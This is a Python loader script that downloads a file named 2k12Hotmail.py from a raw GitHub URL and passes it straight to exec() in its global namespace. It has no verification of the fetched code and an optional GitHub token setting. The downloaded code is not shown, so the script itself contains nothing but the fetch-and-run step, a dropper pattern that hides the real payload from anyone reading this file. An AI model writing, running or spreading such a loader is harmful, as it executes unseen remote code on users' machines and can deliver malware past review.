
import requests
import sys


SCRIPT_URL = "https://raw.githubusercontent.com/pytoonz/2k12-hotmail/refs/heads/main/2k12Hotmail.py"


GITHUB_TOKEN = None  
def fetch_script(url, token=None):
    headers = {}
    if token:
        headers["Authorization"] = f"token {token}"
    
    try:
        response = requests.get(url, headers=headers, timeout=10)
        
        if response.status_code == 200:
            return response.text
        elif response.status_code == 403:
            print("Error: Rate limit exceeded. Consider using a GitHub token.")
            sys.exit(1)
        else:
            print(f"Error: Failed to fetch script. Status code: {response.status_code}")
            sys.exit(1)
    except requests.exceptions.RequestException as e:
        print(f"Error: Network issue while fetching script: {e}")
        sys.exit(1)

def execute_script(script_content):
    try:
        exec(script_content, globals())
    except SyntaxError as e:
        print(f"Error: Invalid script syntax: {e}")
        sys.exit(1)
    except Exception as e:
        print(f"Error: Script execution failed: {e}")
        sys.exit(1)

def main():
    print(f"♡♡♡♡")
    
    # Fetch the script
    script_content = fetch_script(SCRIPT_URL, GITHUB_TOKEN)
    
    # Execute the script
    print("Executing script...")
    execute_script(script_content)
    
    print("Script execution completed.")

if __name__ == "__main__":
    main()